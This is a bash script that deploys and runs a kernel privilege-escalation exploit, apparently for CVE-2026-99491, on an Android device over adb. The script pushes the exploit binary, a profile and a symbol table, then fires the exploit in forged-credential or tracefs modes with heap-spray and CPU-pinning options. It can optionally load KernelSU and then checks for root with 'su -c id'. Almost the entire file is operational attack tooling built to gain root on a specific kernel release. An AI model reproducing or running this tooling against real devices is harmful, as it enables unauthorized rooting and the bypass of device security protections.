#!/usr/bin/env bash
# Deploy and run the CVE-2026-99491 EXP through adb shell from the host.
#
# Modes (--mode, default real_cred):
#   real_cred    [verified]      forged-cred endgame + inline KSU (verified target full success)
#   tracefs      [non-mainline]  legacy tracefs direct-cred (maintained; 2026-11-22 rework 5/5)
#   no-tracefs   [non-mainline]  real_cred fork, swap + fork/exec KSU (maintained; 5/5 block)
#
# --ksu is mode-specific and never implicit.  --cache only extracts/caches
# ksud + kernelsu.ko and does not fire the exploit.  The flat JSON profile is
# the source of truth for fixed values: it is deployed with the binary and
# passed via --profile.  The verified target-release and exact-release ko-syms
# table checks still apply.
#
# Supported target: 6.12.58-android16-6-g142ddad31e60-abogki576095858-4k.
#
# Usage:
#   scripts/run_adb.sh [options] [-- extra exp args]
#
# Options:
#   --mode NAME        real_cred (default), tracefs or no-tracefs
#   --mode=NAME        same as --mode NAME
#   --ksu              run the mode-specific KernelSU loading
#   --cache            extract/cache ksud + kernelsu.ko only
#   --pm-backend NAME  auto (default), pm or binder; binder is opt-in only
#   --profile PATH     host JSON profile (default data/profile.json)
#   --deploy           push the binary/profile and, for ksu, the table (default)
#   --no-deploy        use the binary/table already on the device
#   --syms PATH        host ko-syms file (default data/ko_syms_<device release>.txt)
#   --device-dir DIR   device directory (default /data/local/tmp/cve99491)
#   --timeout SEC      per-run timeout (default 600)
#   --log-dir DIR      local log directory
#   --no-verify        skip the post-run getenforce/su check (ksu)
#   --cache-reset      delete the device extraction cache and exit
#   --reboot           reboot and wait for boot before running
#   --spray N          spray count passed to exp
#   --spread N MS      spray count and spread window passed to exp
#   --cpu N            pinned CPU passed to exp
#   --force-fire       bypass the one-fire-per-boot guard (not PARKED)
#   -h, --help         show this help
#
# Environment: ADB, ANDROID_SERIAL, DEVICE_DIR, MODE, KSU, CACHE, PM_BACKEND,
#              PROFILE, TIMEOUT, LOG_DIR, SYMS, TARGET_RELEASE.
set -euo pipefail

REPO=$(cd "$(dirname "$0")/.." && pwd)
ADB=${ADB:-adb}
DEVICE_DIR=${DEVICE_DIR:-/data/local/tmp/cve99491}
MODE=${MODE:-real_cred}
KSU=${KSU:-0}
CACHE=${CACHE:-0}
PM_BACKEND=${PM_BACKEND:-auto}
TARGET_RELEASE=${TARGET_RELEASE:-6.12.58-android16-6-g142ddad31e60-abogki576095858-4k}
DEPLOY=1
VERIFY=1
FORCE_FIRE=0
TIMEOUT=${TIMEOUT:-600}
SYMS=${SYMS:-}
PROFILE=${PROFILE:-$REPO/data/profile.json}
LOG_DIR=${LOG_DIR:-"$REPO/logs/adb-$(date +%Y%m%d-%H%M%S)"}
EXP=${EXP:-$REPO/build/exp}
REBOOT=0
CACHE_RESET=0
EXTRA=()

usage() {
    awk 'NR > 1 { if ($0 !~ /^#/) exit; sub(/^# ?/, ""); print }' "$0"
}

while [ $# -gt 0 ]; do
    case "$1" in
        --mode)       MODE=${2:?missing mode}; shift 2 ;;
        --mode=*)     MODE=${1#--mode=}; shift ;;
        --ksu)        KSU=1; shift ;;
        --cache)      CACHE=1; shift ;;
        --pm-backend) PM_BACKEND=${2:?missing backend}; shift 2 ;;
        --pm-backend=*) PM_BACKEND=${1#--pm-backend=}; shift ;;
        --deploy)     DEPLOY=1; shift ;;
        --no-deploy)  DEPLOY=0; shift ;;
        --syms)       SYMS=${2:?missing path}; shift 2 ;;
        --profile)    PROFILE=${2:?missing path}; shift 2 ;;
        --profile=*)  PROFILE=${1#--profile=}; shift ;;
        --device-dir) DEVICE_DIR=${2:?missing dir}; shift 2 ;;
        --timeout)    TIMEOUT=${2:?missing seconds}; shift 2 ;;
        --log-dir)    LOG_DIR=${2:?missing dir}; shift 2 ;;
        --no-verify)  VERIFY=0; shift ;;
        --cache-reset) CACHE_RESET=1; shift ;;
        --reboot)     REBOOT=1; shift ;;
        --force-fire) FORCE_FIRE=1; EXTRA+=(--force-fire); shift ;;
        --spray)      EXTRA+=(--spray "${2:?missing count}"); shift 2 ;;
        --spread)     EXTRA+=(--spread "${2:?missing count}" "${3:?missing ms}");
                      shift 3 ;;
        --cpu)        EXTRA+=(--cpu "${2:?missing cpu}"); shift 2 ;;
        -h|--help)    usage; exit 0 ;;
        --)           shift; EXTRA+=("$@"); break ;;
        *)
            echo "unknown option: $1" >&2
            usage >&2
            exit 2
            ;;
    esac
done

case "$MODE" in
    real_cred|tracefs|no-tracefs) ;;
    *)
        echo "unknown mode: $MODE (use real_cred, tracefs or no-tracefs)" >&2
        usage >&2
        exit 2
        ;;
esac
case "$KSU" in 0|1) ;; *) echo "KSU must be 0 or 1" >&2; exit 2 ;; esac
case "$CACHE" in 0|1) ;; *) echo "CACHE must be 0 or 1" >&2; exit 2 ;; esac
case "$PM_BACKEND" in
    auto|pm|binder) ;;
    *) echo "unknown pm backend: $PM_BACKEND (use auto, pm or binder)" >&2
       exit 2 ;;
esac
if [ "$CACHE" = 1 ] && [ "$KSU" = 1 ]; then
    echo "[!] --cache is extraction-only; ignoring --ksu" >&2
    KSU=0
fi
if [ "$CACHE" = 0 ]; then
    case "$MODE" in
        tracefs)
            echo "[!] tracefs mode is non-mainline (maintained; 2026-11-22 rework 5/5); real_cred is the default" >&2
            ;;
        no-tracefs)
            echo "[!] no-tracefs mode is non-mainline (maintained); its KSU path measured a 5/5 clean-boot block" >&2
            ;;
    esac
fi

command -v "$ADB" >/dev/null 2>&1 || { echo "adb not found: $ADB" >&2; exit 2; }

mkdir -p "$LOG_DIR"

reboot_wait() {
    "$ADB" reboot
    "$ADB" wait-for-device
    for _ in $(seq 1 120); do
        [ "$("$ADB" shell getprop sys.boot_completed 2>/dev/null |
             tr -d '\r')" = 1 ] && return 0
        sleep 2
    done
    echo "device did not finish booting" >&2
    return 4
}

if [ "$CACHE_RESET" = 1 ]; then
    "$ADB" wait-for-device
    "$ADB" shell "rm -rf '$DEVICE_DIR/cache'" || true
    echo "[*] cache reset: $DEVICE_DIR/cache"
    exit 0
fi

[ -f "$EXP" ] || { echo "missing $EXP (run make exp)" >&2; exit 2; }

if [ "$REBOOT" = 1 ]; then
    reboot_wait
fi
"$ADB" wait-for-device
DEV_REL=$("$ADB" shell uname -r 2>/dev/null | tr -d '\r' || true)
echo "=== device release=$DEV_REL"
if [ -z "$DEV_REL" ]; then
    echo "[-] cannot read the device release (uname -r)" >&2
    exit 4
fi
if [ "$DEV_REL" != "$TARGET_RELEASE" ]; then
    echo "[-] unsupported device release: $DEV_REL" >&2
    echo "[-] this tree targets $TARGET_RELEASE (override with TARGET_RELEASE)" >&2
    exit 2
fi

[ -f "$PROFILE" ] || { echo "missing profile: $PROFILE" >&2; exit 2; }
read -r PROF_REL PROF_WORKDIR <<<"$(python3 -I -c '
import json, sys
try:
    p = json.load(open(sys.argv[1]))
except Exception as exc:
    print("profile: %s" % exc, file=sys.stderr)
    sys.exit(1)
if p.get("format") != 1 or p.get("cve") != "CVE-2026-99491" or \
        p.get("arch") != "arm64":
    print("profile: schema/identity mismatch", file=sys.stderr)
    sys.exit(1)
rel = p.get("release")
if not isinstance(rel, str) or not rel:
    print("profile: missing release", file=sys.stderr)
    sys.exit(1)
print(rel, p.get("ksu_workdir", ""))
' "$PROFILE")"
if [ "$PROF_REL" != "$DEV_REL" ]; then
    echo "[-] profile release $PROF_REL does not match device release $DEV_REL" >&2
    exit 2
fi
PROFILE_DEV="$DEVICE_DIR/profile.json"
if [ -n "$PROF_WORKDIR" ] && [ "$PROF_WORKDIR" != "$DEVICE_DIR" ]; then
    echo "[*] profile ksu_workdir=$PROF_WORKDIR overridden by --workdir $DEVICE_DIR"
fi

BOOT=$("$ADB" shell cat /proc/sys/kernel/random/boot_id 2>/dev/null |
       tr -d '\r' || true)

read_marker() {
    "$ADB" shell "cat '$1' 2>/dev/null" 2>/dev/null | tr -d '\r' || true
}

same_boot() {
    local marker

    marker=$(read_marker "$1")
    [ -n "$BOOT" ] && [ -n "$marker" ] && [ "$marker" = "$BOOT" ]
}

if [ "$CACHE" = 0 ]; then
    if same_boot "$DEVICE_DIR/PARKED"; then
        echo "PARKED=1: $DEVICE_DIR/PARKED matches this boot; reboot before another run (--force-fire does not bypass PARKED)" >&2
        exit 3
    fi
    if [ "$FORCE_FIRE" != 1 ] && same_boot "$DEVICE_DIR/exp.bootid"; then
        echo "RUN=1: $DEVICE_DIR/exp.bootid matches this boot; the binary already fired on this boot (reboot, or use --force-fire)" >&2
        exit 3
    fi
fi

NEED_SYMS=0
SYMS_DEST=""
if [ "$KSU" = 1 ]; then
    NEED_SYMS=1
    if [ -z "$SYMS" ]; then
        SYMS="$REPO/data/ko_syms_$DEV_REL.txt"
    fi
    if [ ! -f "$SYMS" ]; then
        echo "missing $SYMS for device $DEV_REL" >&2
        exit 2
    fi
    SYMS_DEST="ko-syms-${DEV_REL}.txt"
fi

syms_release() {
    local base
    base=$(basename "$SYMS")
    case "$base" in
        ko_syms_*.txt) base=${base#ko_syms_} ;;
        ko-syms-*.txt) base=${base#ko-syms-} ;;
        *) return 1 ;;
    esac
    echo "${base%.txt}"
}

if [ "$NEED_SYMS" = 1 ]; then
    if table_rel=$(syms_release); then
        if [ "$table_rel" != "$DEV_REL" ]; then
            echo "ko-syms table is for $table_rel, device runs $DEV_REL" >&2
            exit 4
        fi
    fi
    # Unknown table name: deploy under the device release; ko_patch still
    # validates the table header before any module load.
fi

deploy() {
    "$ADB" shell "mkdir -p '$DEVICE_DIR'"
    # Push to .new and rename atomically: overwriting an executable or data
    # file while a parked holder still maps it can leave a zeroed file.
    "$ADB" push "$EXP" "$DEVICE_DIR/exp.new" >/dev/null
    "$ADB" shell "chmod 755 '$DEVICE_DIR/exp.new' && mv -f '$DEVICE_DIR/exp.new' '$DEVICE_DIR/exp'"
    "$ADB" push "$PROFILE" "$PROFILE_DEV.new" >/dev/null
    "$ADB" shell "chmod 644 '$PROFILE_DEV.new' && mv -f '$PROFILE_DEV.new' '$PROFILE_DEV'"
    echo "[*] deployed $PROFILE -> $PROFILE_DEV"
    if [ "$NEED_SYMS" = 1 ]; then
        "$ADB" push "$SYMS" "$DEVICE_DIR/$SYMS_DEST.new" >/dev/null
        "$ADB" shell "mv -f '$DEVICE_DIR/$SYMS_DEST.new' '$DEVICE_DIR/$SYMS_DEST'"
        echo "[*] deployed $SYMS -> $DEVICE_DIR/$SYMS_DEST"
    fi
    local want got
    want=$(md5sum "$EXP" | awk '{print $1}')
    got=$("$ADB" shell "md5sum '$DEVICE_DIR/exp'" | awk '{print $1}' | tr -d '\r')
    if [ "$want" != "$got" ]; then
        echo "md5 mismatch: host=$want device=$got" >&2
        exit 3
    fi
    echo "[*] deployed $EXP -> $DEVICE_DIR/exp (md5 $want)"
}

if [ "$DEPLOY" = 1 ]; then
    deploy
fi

cmd="./exp --mode=$(printf '%q' "$MODE") --profile $(printf '%q' "$PROFILE_DEV") --workdir $(printf '%q' "$DEVICE_DIR") --pm-backend=$(printf '%q' "$PM_BACKEND")"
if [ "$KSU" = 1 ]; then
    cmd+=" --ksu --syms $(printf '%q' "$DEVICE_DIR/$SYMS_DEST")"
fi
if [ "$CACHE" = 1 ]; then
    cmd+=" --cache"
fi
for a in "${EXTRA[@]}"; do
    cmd+=" $(printf '%q' "$a")"
done

tag="$MODE"
[ "$KSU" = 1 ] && tag+="-ksu"
[ "$CACHE" = 1 ] && tag+="-cache"
log="$LOG_DIR/run-$tag-$(date +%H%M%S)-$$.log"
echo "=== profile host=$PROFILE device=$PROFILE_DEV release=$PROF_REL"
echo "=== mode=$MODE ksu=$KSU cache=$CACHE pm_backend=$PM_BACKEND device=$("$ADB" shell getprop ro.product.device | tr -d '\r')"
echo "=== ${ADB} shell \"cd $DEVICE_DIR && $cmd\""
set +e
timeout "$TIMEOUT" "$ADB" shell "cd '$DEVICE_DIR' && $cmd" 2>&1 | tee "$log"
rc=${PIPESTATUS[0]}
set -e
echo "=== rc=$rc log=$log"

if [ "$CACHE" = 0 ] && same_boot "$DEVICE_DIR/PARKED"; then
    echo "PARKED=1: $DEVICE_DIR/PARKED matches this boot; reboot before another run"
fi

if [ "$VERIFY" = 1 ] && [ "$KSU" = 1 ]; then
    echo "=== verify:"
    "$ADB" shell 'getenforce; grep "^kernelsu " /proc/modules' 2>&1 || true
    echo "--- su -c id (15s timeout):"
    timeout 15 "$ADB" shell 'su -c "id"' 2>&1 || \
        echo "[!] su check failed or timed out"
fi

exit "$rc"
